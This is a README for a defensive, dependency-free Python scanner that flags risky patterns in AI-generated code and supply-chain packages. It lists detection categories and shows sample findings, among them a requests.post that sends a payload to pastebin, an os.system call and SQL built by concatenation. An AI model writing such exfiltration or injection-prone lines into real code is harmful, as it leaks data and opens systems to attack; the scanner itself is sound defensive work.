# AI Code Scanner

A lightweight, dependency-free **defensive** scanner for source code that flags dangerous patterns commonly found in **AI-generated code** and **supply-chain attacks** (the dominant attack vector trend of 2025–2026).

## What it detects

| Category | Examples |
|----------|----------|
| **Execution hazards** | `eval`, `exec`, `os.system`, `subprocess`, dynamic import, `child_process.exec` |
| **Data exfiltration** | requests/curl to pastebin/hastebin/file.io, upload to external hosts, suspicious user-agents |
| **Obfuscation** | long base64/hex strings, XOR loops, `eval(base64...)` combos |
| **Supply chain** | suspicious postinstall/preinstall scripts, download-during-install, deobfuscation in setup |
| **Insecure AI patterns** | SQL injection via concatenation, command injection, eval of user input, weak crypto |
| **Hardcoded credentials** | passwords, API keys, private keys |
| **AI-generated code heuristics** | swallowed exceptions, placeholder TODOs |

## Usage

```bash
# Scan one or more files
python3 ai-code-scan.py suspicious.py ai_generated.js

# Scan a folder (skips node_modules, dist, build, etc.)
python3 ai-code-scan.py --dir ./src

# Save results to JSON
python3 ai-code-scan.py ./src --report out.json
```

## Example output

```
[suspicious.py]
  [!] L4 subprocess/system (high, execution)
       os.system(cmd)
  [!] L9 URL mencurigakan (high, exfil)
       requests.post("https://pastebin.com/api/api_post.php", data=payload)
  [!] L12 SQL injection (concat) (high, insecure)
       query = "SELECT * FROM users WHERE name = '" + user + "'"
```

## Features

- **Self-contained** — no third-party dependencies, pure Python stdlib
- **Line numbers** reported for every finding
- **Categorized** findings (execution, exfil, obfuscation, supply_chain, insecure, credentials, ai_generated)
- **Severity levels** (high / medium / low)
- Skips minified/bundled files and binary formats to reduce noise
- JSON report output

## Important disclaimer

All findings are **heuristic indicators** for **manual review** and **defensive/mitigation** purposes. The presence of a flagged pattern (e.g. `eval`, `base64`, `os.system`) does **not** mean the code is malicious — many are used legitimately. Always verify results manually.

## Security note

Never commit secrets/credentials into this repository. Use the tool as part of a code-review or CI pipeline to catch dangerous patterns before they ship.
